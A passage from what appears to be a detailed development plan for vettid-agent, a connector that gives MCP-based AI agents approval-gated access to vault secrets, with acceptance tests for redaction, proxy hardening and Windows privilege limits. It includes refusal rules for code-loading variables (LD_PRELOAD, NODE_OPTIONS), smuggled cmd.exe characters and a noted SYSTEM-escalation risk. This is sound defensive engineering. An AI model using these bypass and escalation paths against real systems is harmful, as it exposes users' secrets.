| A1.3 | Linux TPM 2.0 protector (pure-Go TPM library, resource manager device), with the fallback rule of AG3 | On a TPM machine: sealed key unseals; the state copied to another machine does not open; without a TPM, the passphrase protector is chosen and `status` says so. CI uses a software TPM simulator where available |
| A1.4 | Windows DPAPI protector (user scope, `golang.org/x/sys/windows`) | Windows job: round trip; another user cannot open (manual check recorded in the PR) |
| A1.5 | macOS Keychain protector (cgo; option A, §4.2): the data protection keychain only, `ThisDeviceOnly`, not synchronizable; `errSecMissingEntitlement` falls back to the passphrase protector with the reason | macOS job: the item's attributes (format) and the missing-entitlement path (an unsigned test binary falls back and says why). The round trip (the item is not synchronizable; deleting it makes the state unopenable) is a manual check on the owner's Mac once the signed app bundle of A5 exists |

### A2 — Pairing, the vault session, access sessions

*Status: done (A2.1 #22; A2.2 #23; A2.3 #24; A2.4 #32; follow-ups #25, #33).*

| PR | Contents | Acceptance |
|---|---|---|
| A2.1 | `vettid-agent pair`: code parsing, name, `client.New` + `Pair`, SAS, wait for `device.paired` / `device.pair.rejected` / 10 minutes, state saved per step | `invite.json`, `handshake.json`; unit tests with recorded messages for paired, rejected and expired; texts of §11 |
| A2.2 | `internal/vaultconn`, run inside `vettid-agent mcp`: one owning goroutine, long-poll collect, dispatch by `re`, save before ack (0.1.13: through vettid-vault's `Config.PersistBatch`, AV1, which hands the save the batch's unsaved responses and events, so the state derived from them is in the same write; vettid-agent #46), token and rekey maintenance, identity rotation, `device.unlinked` and `token_revoked` (AG12) | Unit tests: a crash after save and before ack replays without harm; a crash before save does not lose a rekey (the batch is collected again); `device.unlinked` wipes; `token_revoked` alone stops without wiping |
| A2.3 | `internal/access`: AG8's policy, `device.session.request`, `.granted`, `.ended`, expiry, `session_required`, `owner_check_required`; `status` | Unit tests for every branch of AG8 (one outstanding, 10-minute quiet period after a denial, 6 an hour) |
| A2.5 | (0.1.22; not built) **The short pairing code** (§4.3, VAULT-MESSAGING §6.7.2, RELAY-PROTOCOL §6.9.1): input and normalization, `--relay`, salts, tags, one redeem, the blob opened, then the A2.1 flow | `pair-code.json`; unit tests: (0.1.23) the look-alike inputs of VAULT-MESSAGING 0.94.1 §6.7.2 (a tab, CR or LF, a Zs space, a Pd dash, U+2212 and each of the six invisible characters removed; a non-removed non-ASCII character refused with "codes never contain…" when 8 code points remain, read as a link otherwise); a 404 shows one text and is not retried; a 429, a 5xx and a dropped connection show the relay text and are not retried; a salt list with 3 entries, a bad nonce length, a `salt_id` that does not recompute, or an epoch outside its listing window is refused before any derivation, the last with the clock text; `--relay` forms with a path, a trailing slash or upper case are normalized or refused; a blob that does not open, a wrong `kind` and an expired bundle each end with the same text and nothing saved; a desktop code (purpose `d`) never opens; the code never reaches logs (a test greps the captured output); dev stack: pair by code and compare the SAS |
| A2.4 | `internal/devstack` harness (build tag `devstack`): find or start one dev stack, `vaultctl` as the app (§4.8), the relay mapping; `make devstack-test` running with `-p 1` | **Exit A2 test**: enroll a test vault with `vaultctl`, create and unlock its credential, pair the connector with `session_seconds: 600`, compare the SAS on both sides, see `vault.status` answered, end the session from the app, request a new one and approve it, unlink, see the connector wipe itself. A rejected pairing ends with "Rejected on your phone" |

### A3 — LEASH and the MCP server

*Status: A3.1 #26, A3.2 #27, A3.3 #28, A3.4 #32, A3.5 #43 (0.1.13) and A3.6 #36 are done (follow-ups #30, #34). A3.8a's `internal/run` package is done (#42, #51; 0.1.15; the ask-again rule of §4.4 is #48); the tool, its flags, the `item.run` send and A3.8a's dev-stack checks come with A3.8b. A3.7, A3.8b and A3.9 are not built. (0.1.16) A3.10a to A3.10c, A5.5 and A5.6 (the separate-account mode, AG14) are not built; A3.8b and A3.9 start only after A5.5 (owner edits #1002, #1003 applied 2026-11-21).*

| PR | Contents | Acceptance |
|---|---|---|
| A3.1 | `internal/leash`: grants from `leash.grant.updated` and `leash.grant.list` at each session start, `suspended`, status statement cache and refresh; grants shown by `vettid-agent status` and `leash.connection_info` | `leash.json`; unit tests: a revoked grant is never presented; nothing is presented while suspended; refresh at a quarter of the lifetime |
| A3.2 | `agent.request` (`catalog`, `item.get`, `item.use`) with `approval.waiting`, retries reusing the inner id, pending results kept 10 minutes (AG9), no retry after `forbidden` | Unit tests for allow, refer-then-approve, refer-then-deny, `approval_timeout`, `forbidden`, `owner_check_required`, locked vault |
| A3.3 | `internal/mcp` and `vettid-agent mcp`: the five LEASH tools over stdio, the local rate limit, golden files; README section for configuring MCP clients | Golden files; an MCP client library test drives `tools/list` and every tool against a fake vault connection; a second `mcp` on the same state exits with "in use by another agent app"; nothing is written to standard output but MCP messages |
| A3.4 | Dev-stack LEASH tests | **Exit A3 test**: with `vaultctl` as the app: a share rule for the agent (`share set -agent`, `ask`) → `leash.list_available` empty until the member approves the item → `leash.request_secret` returns the value; an `auto` rule within limits returns at once; past `per_hour` the request is referred and approved; `leash.execute_action` returns the HMAC the test computes; a critical item is never listed or readable; revoking the rule stops reads at once; a loop of refused requests suspends the connector and `leash.connection_info` shows it; `leash.agent.resume` restores it. **Hold step** (owner decision, 2026-10-18), against the real clock: set `owner_check.interval_seconds` to 3,600, wait for the deadline (about 65 minutes), see `owner_check_required`; a check and then a `vault.status` that is not held end it. Opt-in (`make devstack-hold-test`), not part of `make devstack-test`; no dev clock is added to the vault |
| A3.5 | Grant-set sequence numbers (§4.5; after AV7): the highest `grant_seq` kept in the state file; a higher one replaces the set; a lower one ignored; an equal one gives only fresher statements; `gen` kept for marks learned outside the sets; the `leash` state member at `"v": 2` | Unit tests: a list sent before a revocation and received after it does not bring the grant back; a higher-numbered update adds a grant; an equal number keeps the set and refreshes statements; a grant marked `not_found` stays dead under an equal or higher number until this process's own list answers; the pairing batch's number is not recorded; a re-paired state starts with none; a list or update without `grant_seq`, or with 0, is ignored and paced as a failed list, with `vault_too_old`; a `"v": 1` state member reads as number unknown |
| A3.6 | **README note now** (AG13; before any vault change): the note of §11 "README note" in vettid-agent's README, in the MCP section. **Done** in vettid-agent #36 (`5cd72fe`), with the text as merged | The README carries the text exactly |
| A3.7 | **Reveal as the last resort** (§4.9 "Reveal"; after AV9): `leash.request_secret`, and `leash.check_status` for an `item.get`, answer in one text block, no `structuredContent`, no output schema; descriptions in AG13's order; `ways`, `programs` and `hosts` in `leash.list_available`; `way_not_allowed` with the allowed ways | Golden files: `tools/list` shows no output schema for `leash.request_secret`, and its answer has exactly one content block and no `structuredContent`; the value appears once in the serialized answer; `way_not_allowed` gives its text with the ways; dev stack: an item without `reveal` refuses `leash.request_secret`, one with it is referred every time and returns the value once approved |
| A3.8a | **`leash.run_with_secret`, part 1** (§4.9 "Run"; after AV9, AV10): resolution and what is refused as a program; the hash, and running exactly what was hashed; the run's own directory; the minimal environment, the `env` allowlist and the code-loading refusals; the three ways to pass the secret; the operator's flags and their startup checks | Unit tests: the child's environment is exactly the minimal set plus the request's (a test program prints it); `LD_PRELOAD`, `NODE_OPTIONS` and `PATH` in `env` refused by the connector's own name rule (a fake vault's binding lists `NODE_OPTIONS`, which the real vault refuses in `leash.item.set`); a program the user can change refused while its entry has no pin; a name the binding does not list refused; a bare name is resolved on the fixed path only; a relative path with a separator refused (on Windows also `\` and a volume); `.bat` and `.cmd` run through `cmd.exe`, with an argument, variable, path or working folder holding a refused character refused (0.1.15); a junction in the path refused; the `sha256` sent is the file's; a file renamed, replaced or written in place between the hash and the start does not run (Windows: the write and the rename fail while held, and a started image that is not the held file is ended; Linux: the sealed copy runs; macOS: the copy runs, the remaining gap stated); a `#!` script refused, and a volume that is neither NTFS nor ReFS refused; the secret file is owner-only and gone after the run, and `run/` is emptied at start after a simulated crash; `--run-path` refuses a missing, relative or changeable directory or one below a changeable one, and more than 16; `--run-env` refuses a bad name and more than 32. Dev stack: a bound program's first run is referred with `program_unrecorded`, a matching later one runs without a prompt with `each: false`, a changed file, or a copy of the pinned file run from another folder, is referred with `program_changed`; a bound shell or interpreter is still referred; an unbound one is referred and the approval shows argv, directory and how; a shell is flagged |
| A3.8b | **`leash.run_with_secret`, part 2** (§4.9 "Run" and "Redaction"): output redaction, process group or job and its kill, the time, size and concurrency limits, `truncated`, referred runs started at once ; (0.1.15) also, moved from A3.8a: the `leash.run_with_secret` tool, the `--run-path` and `--run-env` flags with their startup checks, the `item.run` send, the run/proxy missing-`value` backstop, a check of the secret's variable name against `cmd.exe`'s own names, and A3.8a's dev-stack acceptance. (0.1.16) Starts only after A5.5; runs only in the separate-account mode (AG14), where `--run-path` and `--run-env` are read from the service's administrator-only configuration, not flags (§4.9), so the tool answers `separate_account_required` without the service and the process is started by A3.10c's runner start. (0.1.31, from vettid/vettid-agent#105) **The copy-back's destination, in one order:** (1) the vault checks `output.folder`, the string in the request, as text against the binding (VAULT-MESSAGING §10.11); it resolves nothing. (2) At copy-back, before any file is created, the service checks the same string against the current writable binding again; if it fails, copy-back ends and no output file is made (the stub holds no keys or state, A3.10a; the service checks, §4.9). (3) Only then does the stub pass that exact string to `files.WriteNew`, never a resolution of it. `WriteNew` opens it and verifies it before it creates anything: a link anywhere in it gives `ErrLinkInPath`, and a final path other than that string gives `ErrNotFinalPath` (a `subst` or mapped drive, another case, an 8.3 name, a `\\?\` form). A folder on a folder-mounted volume can never be an output folder: the folder the volume is mounted on is a mount point, so it is refused as a link. `WriteNew` pins the folder object it opened, so a folder renamed after it is opened still receives the output (as built; a choice for the owner). Which of the two errors a refusal gets is best effort (a link swapped out before the check, or a failed check, gives `ErrNotFinalPath`), so the notice for `ErrNotFinalPath` never says that no link was used. Each maps to a fixed notice, NEW (§11); the error's own text, which holds paths, is never shown or sent | Unit tests: each of the redacted forms of §4.9 is replaced, also when split across reads and in standard error; a value never appears in the answer, the logs or the run directory after the run; the time limit kills the whole process group; output past 1 MiB is truncated and flagged, and so is output cut at 64 KiB; a third run is `rate_limited_local` and no `item.run` is sent for it; a referred run starts when the approval arrives and its redacted answer is kept for `check_status`; runs are killed when the connector exits |
| A3.9 | **`leash.open_proxy`, `leash.close_proxy`** (§4.9 "Proxy"; after AV9, AV11). (0.1.16) Starts only after A5.5; only in the separate-account mode (AG14), the proxy living in the service, closing when its stub leaves | Unit tests against a local TLS test server with a test root: the header is added only to the bound host; an incoming copy of the header is dropped; a wrong token, a wrong `Host`, an `Origin` header, an absolute-form or `CONNECT` request get 403 or 405 and reach nothing; a redirect to another host becomes 502 `redirect_refused`, one to the same host is rewritten; the value and its encodings in response headers and body (also across chunk boundaries) are replaced; a compressed response is refused; a certificate not valid for the host fails; the proxy closes at `expires_at`, at `leash.close_proxy` and when the session ends. (0.1.42) Also: `Range`, `If-Range`, `Referer`, `Cookie`, `Forwarded`, `X-Forwarded-For`, `X-Original-URL`, `X-HTTP-Method-Override`, `Accept-Charset` and `Want-Digest` (any case) never reach the host; `TRACE` gets 405; a header name with `_` gets 400 `request_refused`, as do a declared request trailer and a target with a fragment; differing `Content-Length` lines get the library's 400, equal ones reach the host as one, `Transfer-Encoding: gzip, chunked` gets the library's 501 and `Expect: x` its 417; an undeclared trailer ends the request; a 206, a `multipart/byteranges` body or a `Bytes` `Content-Range` answer becomes 502 `partial_response`, while an item-unit `Content-Range` on a 200 passes; a `charset=utf-16` or `charset=Shift_JIS` answer, or a UTF-16 byte-order mark, gets 502 `encoded_response`, as do a `text/plain;charset=utf-16;;`, a `text/plain;charset=utf-8;;`, an `application/json;;`, a `text/plain; charset=utf-8 x` and a `charset=utf-8; charset=utf-8` and a `charset=utf-16; charset*=utf-8''utf-8` answer and `charset=utf-7`, while `charset=utf8`, `charset="UTF-8"`, `charset=latin1`, `charset=CP1252`, `charset=us-ascii`, `application/json` with no charset, and a 204 and a 200 with no `Content-Type`, pass; a head over 1 MiB gets 502 `response_too_large`, as does a declared body of 64 MiB + 1 (unread), while a `HEAD` answer declaring it passes; the ninth request in flight gets 503 `proxy_busy`; a request at and after `expires_at` by a stepped test clock (built without a monotonic reading) gets 503 `proxy_closed` and the proxy closes, a request waiting on the host when the proxy closes (`leash.close_proxy`, and `expires_at`) gets 503 `proxy_closed`, and with no request the minute check closes it; a slow agent body gets 504 `host_timeout`; two `Location` headers on a 201 or a 302 give 502; a relative `Location` is rewritten; a `//other.example/` one gives 502 on a 302 and is dropped on a 201; no answer carries `Content-MD5`, `Digest`, `Content-Digest` or `Repr-Digest`; no answer passed on from the host carries a `Content-Length` (one with a body, an empty one included, is chunked; a `HEAD`, 204 or 304 has none); an answer whose status line reads `HTTP/1.0`, `HTTP/0.9`, `HTTP/1.2` or `HTTP/2.0`, a body with no status line, and an HTTP/1.1 answer with `Transfer-Encoding: gzip`, give 502 `response_unreadable` (not `host_unreachable`), as do a malformed head and a host that closes the connection while the request body is being sent, while a timeout waiting for the head gives 504 `host_timeout` and a body read failure after a flushed 200 head cuts the answer; `Expect: x` with a wrong proxy token in the path gets 417, not 403; `GET / HTTP/2.0` gets the library's 505; `OPTIONS *` gets 405; a valid `Content-Length` beside `chunked` is ignored; the host's trailers and reason phrase never reach the agent; a cut answer (64 MiB, deadline, close, a declared length not reached) sends none of the bytes the redaction window held; a 1xx is never passed back and a ninth gives 502; an `item.proxy` answer with `value` present and an unknown or case-variant member, or missing one of the six besides `value`, opens no proxy (`protocol_error`); one with `withheld: true`, or with no `withheld` and no `value`, asks again whatever else it carries, its value zeroed; one with `withheld: false` and no `value`, or with no `withheld` and `"value": null`, is `protocol_error`; and one whose `expires_at` is past opens no proxy. (0.1.43) Also: an empty `Content-Type` and a lone `charset*=utf-8''utf-8` give 502 `encoded_response`; a malformed chunked body from the agent gives 502 `response_unreadable`; an empty `Expect` passes; a final status of 000, 099, 600 or 999 gives 502 `response_unreadable` while 500 and 599 pass; `?expand[]=x&filter[name]=y` reaches the host byte for byte, while `[` or `]` in the path, `%3F[`, and in the query `{`, `}`, `|`, `^`, `"`, a backtick, `\`, `<`, `>` and a byte past ASCII get 400 `request_refused`, and a space or a control in the path or the query, and `%zz` in the path, get the library's plain 400 (no code) and reach nothing; a response header whose name holds the value in another case is dropped; with a value chosen so that the whole field's unpadded base64 starts and ends with the same character, the stream of that base64 followed by it less its first character, with the first read ending at least the longest form's length after the first copy's start and before the second copy's end, gives exactly one `[REDACTED]` at every first-read length, as does each overlap of forms (a hex chain overlapping by one digit, the JSON form of a value that starts and ends with a backslash, a self-repeating value written back to back); for random bodies and random reads the stream equals whole-body redaction; the bytes held before a pause do not depend on whether the agent's guess is a prefix of any form; a run longer than the stream can hold cuts the answer and sends none of it; (0.1.44) with the run limit shortened for the test, a run of exactly the limit passes and one byte longer cuts, alike for reads of 1, 4 and 32,768 bytes with more body after the run and for reads of 8 at the body's end, and a run over it found only at the body's end cuts the answer end to end; the bytes held before a pause do not depend on a guess after a whole occurrence either, nor on a guess at a prefix of a base64 or hex form or of the whole field; with the limit set to a longest form's length the binding opens, and with it one byte shorter it is refused (also where only the whole field's form is that long), the refused forms cleared, while at the real limit 10 KiB of `<` opens and 11 KiB does not; a binding whose header is `Accept-Encoding` is refused at opening. Dev stack: opening is referred and the approval shows host, header name and length |
| A3.10a | **The stub and the local channel** (0.1.16, AG14; card #15756; AGENT-SEPARATE-ACCOUNT §2, §4; Windows named pipe first, the Unix socket side comes with A5.6). `vettid-agent mcp --name <n>` as the stub: no keys, no state, no values; it passes MCP messages, framed as on stdio, between its standard input and output and the channel, unchanged, and exits when the client closes it (`--name <n>` takes the place of `--state-dir`; a second stub on a pairing gets "in use by another agent app"). The channel's two ends, usable by the service in A3.10b: the pipe `\\.\pipe\vettid-agent-<n>-<random>` created with `FILE_FLAG_FIRST_PIPE_INSTANCE`; an access list giving the member's SID exactly 0x120083 (see the erratum below), never `FILE_CREATE_PIPE_INSTANCE`, and only the service SID may create instances; `PIPE_REJECT_REMOTE_CLIENTS` and NETWORK denied; the client identified from its token at identification level and compared with the recorded member SID, anonymous and AppContainer tokens refused, the process id never used. **(0.1.16, the lead's call) Elevated commands, and who the channel admits:** the access list admits the member's SID and the Administrators group (on Linux, A5.6: the member's group, and root), but an elevated administrator or root who is not the member is admitted only for `pair`, `forget` and `status`, never for tools, and the operation is checked per client: `pair` and `forget` are accepted only from a client whose token shows an elevated administrator (Windows: the Administrators group enabled and a token at high integrity or above, System included, read from the pipe client's token at identification level; Linux: peer uid 0 by `SO_PEERCRED`, the command running under `sudo`), and refused from the member's normal process whatever the client says (the service-side check is A3.10b's). `share` is not built (card #15814, A5.5a). **Every client** (the stub, `pair`, `status` and `forget`) opens the pipe with `SECURITY_SQOS_PRESENT \| SECURITY_IDENTIFICATION` and checks the server by the pipe's owner SID through the open handle (note §4). **The channel takes no path and no configuration from the stub:** only `--name <n>` chooses the pairing, and the service never opens a path the stub names except as a tool's argument (`cwd`; note §4). The stub and service exchange versions on connect and a mismatch is refused with the NEW text of §11. **Without the service** (note §8): a run or proxy tool in a connector with no service installed (the same-account connector) answers `separate_account_required`; a stub whose channel is missing answers any tool with the "No service" text (the lead's call; the note gives both for the same case); neither runs the connector in its own process. No file descriptors or handles cross it **(0.1.17, erratum, the lead's calls, GC #15835; they replace the 0.1.16 wording where it differs.)** (1) The display-name flag is renamed `--label`; `--name <n>` stays the pairing's name. (2) The pipe's name lives in `%ProgramData%\VettID\agent\<n>.json`, owned by Administrators or SYSTEM and read-only for the member, and the stub checks that owner and access list before it reads the name (A3.10b writes it). (3) The service SID is computed from the service name, never read from a file. (4) A pairing name matches `^[a-z0-9][a-z0-9-]{0,31}$`; anything else is refused by the stub, `install` and `pair`. (5) **Without the service, or on a version mismatch, the stub serves MCP itself** (it answers `initialize` and `tools/list` and runs no connector code) **and answers every tool call with the approved text under a code:** `service_not_running` with the "No service" text, `versions_differ` with the "Versions differ" text (§4.1, §11). (6) The member's ACE on the pipe is **0x120083** (`FILE_READ_DATA`, `FILE_WRITE_DATA`, `READ_CONTROL`, `SYNCHRONIZE`, `FILE_READ_ATTRIBUTES`) and never `FILE_APPEND_DATA`, `FILE_WRITE_ATTRIBUTES`, `WRITE_DAC` or `WRITE_OWNER`. **Every client opens the pipe with exactly that mask** (Go: winio's `DialPipeAccess`, not `DialPipe`, which asks for more than the entry grants and would be refused), and the Administrators entry, for `pair`, `forget` and `status`, is the same 0x120083. (7) **`%ProgramData%\VettID\agent`** is created by `install`, owned by Administrators or SYSTEM and not writable by the member; the stub checks the folder and the file (owner and access list) before reading the pipe's name, and a refusal is the code `config_refused` with the NEW text of §11 (§4.1) (0.1.57: as built, the stub checks the file, not the folder, and a refusal is "No service", or `not_allowed` when this account may not open the file; §11 "Refused by account"). (8) **Account names** come from a short hash, never the pairing name (they must fit Windows' 20-character limit): Windows `vtdr-<8 hex>-1` and `-2` (the runners; the connector is the virtual service account `NT SERVICE\vettid-agent-<n>`, 0.1.19), at most 15 characters; Linux `vettid-c-<8 hex>` and `vettid-r-<8 hex>-1` and `-2`; the hex is the first 8 digits of the SHA-256 of the pairing name; `install` refuses a hash that collides with an existing account. The pairing-name pattern stays, and `con`, `nul`, `aux`, `prn`, `com1` to `com9` and `lpt1` to `lpt9` are refused as pairing names (they name devices in file paths). (9) **`vettid-agent pair --name <n>` selects the pairing** in the separate-account mode, and **`--label <text>` sets the name the phone shows** (the old display flag; vettid-agent's code has the retired `init` command only, so the old name is not in it). §11's "Not paired" text already says `pair --name <n>`; the other `pair` texts below are the same-account connector's, where `pair` takes no `--name`. | Windows tests (the note's §10 list): (0.1.17) the member's ACE reads 0x120083 and none of the four refused rights; a name outside the pattern is refused; the stub with no service, and with a version mismatch, answers `initialize`, `tools/list` and each tool call with its code and text; the pipe's configuration file with another owner or a member-writable access list is refused; the pipe refuses another user, an anonymous client, an AppContainer client and a remote one; the stub, `status` and an elevated `pair` each refuse a server whose owner SID is not the service's (a test server run by another user, a squatted pipe); (the squatted name stopping the service from starting, with `status` saying so, is tested with A3.10b's service); a version mismatch is refused with its text; the stub holds no key or state (a run with the state folder unreadable still passes MCP messages); an elevated administrator who is not the member gets no tool answers (`pair`, `forget` and `status` only); the stub exits when the client closes; golden files show stdout carries only MCP messages; no listener but the pipe. Run against a test host and test accounts, never the implementing agent's own (0.1.17, fix round) A stub opens the pipe with exactly 0x120083 and a real stub connects to a real service (a test that fails if the access mask asks for more); the Administrators entry is 0x120083; `%ProgramData%\VettID\agent` or its file owned by a non-administrator or writable by the member is refused with `config_refused` (0.1.57: as built, only the file is checked, and the answer is "No service"); the account names are the hash forms, a name that hashes to an existing account is refused, `con`, `nul`, `aux`, `prn`, `com1` and `lpt9` are refused as pairing names. |
| A3.10b | **The connector service per pairing, Windows** (0.1.16, AG14; card #15757; note §3, §5; after A3.10a). The connector as built (pairing, vault session, LEASH, tools) as a Windows service per pairing, `NT SERVICE\vettid-agent-<n>`, with its privileges cut to `SeChangeNotifyPrivilege` and (0.1.26, owner's a on GC #22341) `SeAssignPrimaryTokenPrivilege` only (no impersonation privilege; the one privilege that starts a process under another token is held for a run's launcher, A3.10c). **(0.1.19, erratum, the owner's decision, GC #15936; measured by the CI probe of vettid/vettid-agent#53 at 1842446 on windows-2025) The connector's account is always the virtual service account, with no local-user fallback.** By default a virtual account holds `SeChangeNotifyPrivilege`, `SeImpersonatePrivilege`, `SeCreateGlobalPrivilege` and `SeIncreaseWorkingSetPrivilege` and lacks `SeAssignPrimaryTokenPrivilege` and `SeIncreaseQuotaPrivilege`. (0.1.19, the seclogon path, now replaced) With the required-privileges list cut to `SeChangeNotifyPrivilege` alone and no LSA grant, the service started holding only that privilege, and `CreateProcessAsUser` was refused (error 1314), as intended then: runs started through the secondary-logon service. **(0.1.26, owner's a on GC #22341) Route A is taken:** the installer grants `SeAssignPrimaryTokenPrivilege` ("Replace a process level token") to `NT SERVICE\vettid-agent-<n>` through LSA, that one privilege only, so the service can `CreateProcessAsUser` a run's launcher on the runner's batch logon (A3.10c; owner's a on #22326). Measured (vettid/vettid-agent#77 at 1edfce7, GC #22418): the service then holds exactly `SeAssignPrimaryTokenPrivilege` and `SeChangeNotifyPrivilege`; `SeIncreaseQuotaPrivilege` is not held and not needed. **Said plainly:** 0.1.19 rejected route A because that privilege alone is widely treated as enough to reach SYSTEM (the public potato-family tools), so a compromised connector could likely become SYSTEM; that reason still holds, and the owner's a grants it to close the windows of the seclogon path (note §2). So the installer (A5.5), and the CI test installer, must do three things: (1) grant `SeAssignPrimaryTokenPrivilege` to the service SID through LSA, and nothing else; (2) set the service's required-privileges list to exactly `SeChangeNotifyPrivilege` and `SeAssignPrimaryTokenPrivilege` (`SERVICE_CONFIG_REQUIRED_PRIVILEGES_INFO`); (3) set `SidType` unrestricted. Uninstall removes the grant before it deletes the service. The service enables the privilege only around its one `CreateProcessAsUser` of a launcher. **The service checks its own token at start and refuses to run** (an Event Log entry, and `status` saying why) **if it holds any privilege beyond `SeChangeNotifyPrivilege` and (0.1.26) `SeAssignPrimaryTokenPrivilege`,** in particular `SeImpersonatePrivilege`, `SeIncreaseQuotaPrivilege` or `SeTcbPrivilege`, **or if its account is in Administrators or in any group beyond the defaults** (the virtual account's default groups are still to be read: step 3 of vettid/vettid-agent#60 did not read them; the self-check compares with that list) (0.1.19, the lead's call). (0.1.26) **A missing grant:** the privilege is in the required-privileges list, so the service control manager refuses the service's start when the account lacks it. (0.1.37, measured on windows-2025 CI by vettid/vettid-agent#117) The refusal is `StartService` failing at once with error 1297 (ERROR_INCOMPATIBLE_SERVICE_PRIVILEGE), not 1314, and the Windows Server 2025 test observed no event 7000 for that start; nothing is read from the Event Log. The stub's own start (`status`, `mcp`, `pair` and `forget` with `--name`) gets the 1297 back and names the missing grant in its not-running text (for `mcp`, on its stderr line; the MCP client's tool answers carry the plain not-running text) (the text is owed to the owner): "most likely" that right when the account's rights can't be read (a member's `status`); that the account no longer holds it, when an elevated caller read it as missing; and, when the account holds it, that the other required privilege (`SeChangeNotifyPrivilege`) is the next to check, since 1297 is any unmet required privilege. `install --repair` gives the grant back (A5.5). The service creates the pipe with its owner set explicitly to the per-service SID (`NT SERVICE\<service name>`, computed from the name), so the stub's and `pair`'s owner check expects that one SID. A program that loads user32 needs a window station and desktop of its own; that is A3.10c's. State under `%ProgramData%\VettID\agent\<n>\`, owner the service SID only; keys by DPAPI of that account (§4.2); a configuration file only administrators can change (the pipe's random name, readable by the member; `--run-path` and `--run-env`). Started on demand by the stub and stopped a while after the last stub leaves, catching up on start (§4.6); the access session treated as unknown after a resume or a clock jump until `vault.status` answers; proxies close when their stub leaves; crash restart by the recovery actions, at most a few times a minute; logs to the Event Log under the pairing's name, with the pairing's name, the tool, the outcome code and a resolved program path only (0.1.41) except the one event AGENT-SEPARATE-ACCOUNT §3 "Logs" (0.1.19) allows: a run ended because the member was found an administrator (Administrators on Windows, `member_is_admin` on Linux) adds its request id, slot and process count, never arguments, `cwd`, variable names or values; `status` shows the latest refusal reasons. A service whose connector account turns out to be the member's or an administrator's refuses runs and proxies, and `status` says why (the runner half is A3.10c's). **The stop rule (the lead's call, §4.9):** the service does not stop while a run is in flight (a referred run still waiting for approval after its stub left counts) or while a run's answer is still kept (10 minutes); its idle stop counts from then. **Elevated commands (the lead's call):** the service accepts `pair` and `forget` only from a client whose token shows an elevated administrator (Administrators group enabled, high-integrity token, read from the pipe client's token at identification level) and refuses them from the member's normal process whatever the client says; the pipe's squatted-name case stops the service from starting and `status` says so | Windows tests (the note's §10 list): the service account's DPAPI opens the state and another account's does not; the service holds no impersonation privilege; the member's account cannot read the state folder or open the service's process; a second Windows user is refused at the pipe; the service starts on a stub's connect and stops after the last leaves; a stub leaves during a run and the service stays up until the run ends and its answer has been kept 10 minutes (also for a referred run still waiting for approval); a squatted pipe name stops the service from starting and `status` says so; the connector's account being made the member's or an administrator's refuses runs and proxies with `status` saying why; a crash restarts it; sleep and resume; the logs hold no value, argument, `cwd`, code, SAS or address; unsigned-build behavior under Defender, SmartScreen and Smart App Control is recorded (Authenticode waits for the business entity, A5.3) (0.1.17, fix round) The pipe's owner is the per-service SID of the virtual service account, and the stub's owner check passes for it and refuses a pipe owned by anyone else. (0.1.17, GC #15862 a) A member whose token holds Administrators, deny-only or enabled, gets `member_is_admin` on every tool, while `status` (and, elevated, `forget`) still work for that member. (0.1.31) The owner kept this (GC #27295, a): an elevated `forget` from that member still works, while `pair` is refused to it (A5.5). vettid/vettid-agent#107 refused that `forget` too; vettid/vettid-agent#110 brings the code in line (0.1.32). (0.1.19, GC #15936; 0.1.26, GC #22341) The started service's token holds exactly `SeChangeNotifyPrivilege` and `SeAssignPrimaryTokenPrivilege` (read from the token, not from the configuration) and no `SeImpersonatePrivilege`, `SeIncreaseQuotaPrivilege` or `SeTcbPrivilege`; the service's `CreateProcessAsUser` of a launcher on a runner's batch logon works; a token holding any other privilege (the default list left in place, or another LSA grant added) is refused by the self-check, and with the grant removed the service does not start (0.1.37: `StartService` fails with 1297, and the windows-2025 CI test of vettid/vettid-agent#117 observed no event 7000 for that start) and `status`, answered by the stub from that start's error, names the missing grant; uninstall removes the grant before the service is deleted; `SidType` reads unrestricted; DPAPI works; a service account added to Administrators or to a group beyond the defaults is refused by the self-check, and `status` (answered by the stub from the service's exit code; the Event Log has the entry) says why. The Windows 10 and 11 client SKUs are not yet measured; the exact-set self-check fails closed if a SKU adds a privilege. |
| A3.10c | **Runner accounts and runs as the runner, Windows** (0.1.16, AG14; card #15758; note §2, §3, §6; after A3.10b). Two local users per pairing, `vtdr-<8 hex>-1` and `-2` (the hash of A3.10a (8), at most 15 characters). **Their rights (0.1.26, owner's a on GC #22326; note §3):** `install` grants the two runners `SeBatchLogonRight` and checks the effective right (measured, vettid/vettid-agent#77 at 1edfce7, GC #22418: the batch logon works with it); the batch right is the lead's call under #22326 a; **console logon is denied** (`SeDenyInteractiveLogonRight`, the owner's a on GC #22440, which partly supersedes #15936's console allowance; it also refuses `runas`, an interactive logon; a batch logon is not affected), `install` granting the deny and uninstall removing it; said plainly, the batch right also lets a leaked password make a batch logon or register a batch or S4U task as the runner (task creation from a run stays closed by the Tasks deny entry, re-measured with the right granted); the denies of console logon, RDP logon (`SeDenyRemoteInteractiveLogonRight`) and network logon (`SeDenyNetworkLogonRight`) are re-checked only by the elevated `status` and at install and upgrade (an administrator can read LSA rights; the service cannot: `LsaEnumerateAccountRights` returns STATUS_ACCESS_DENIED, 0xC0000022, measured by vettid/vettid-agent#60; not measured: a network-logon attempt with the runner's password should fail with 1385, and RDP denial cannot be checked that way); "password never expires"; hidden from the sign-in screen (`SpecialAccounts\UserList`); a random password that meets the computer's local complexity policy (`install` checks the policy and refuses when it cannot make one), kept only under the connector's DPAPI, never shown or logged. (0.1.19, on the seclogon path, now replaced: the runners had the interactive right and no batch right.) **The BATCH group:** every token of a run carries BATCH, and what BATCH is granted on a machine is not examined; the README gets a "Batch" counterpart to its "Interactive users" sentence (wording owed to the owner, §11's README marker). **Lockout:** a process that guesses a runner's password can lock that runner (a denial of service only, never an entry); `status` says the runner is locked. **A run starts in stages (the lead's call, 0.1.19; the path changed in 0.1.26, owner's a on GC #22326 and #22341: `LogonUser` and `CreateProcessAsUser` by the service, in place of the secondary-logon service).** "Measured" is #77 at 1edfce7 (#22418) unless another commit is named; the rest is design, measured in #77 before it is built. (a) **The service starts the launcher** (in the administrator-only folder with the program files), holding `SeAssignPrimaryTokenPrivilege` (A3.10b), in this order: the run's kill-on-close job made with its UI limits and the output pipes; `LogonUser` with the runner's name and password, `LOGON32_LOGON_BATCH` (measured: the token's groups are BATCH, CONSOLE LOGON and LOCAL, no INTERACTIVE; an interactive logon also works, a service logon is refused; batch is used); the run's logon SID read **from the token it holds** (exactly one `S-1-5-5-x-y` entry; no as-created descriptor is needed); the per-run desktop and the station entry made for that logon SID; the token's default list set, before any process exists on it, to `D:(A;;GA;;;<logon 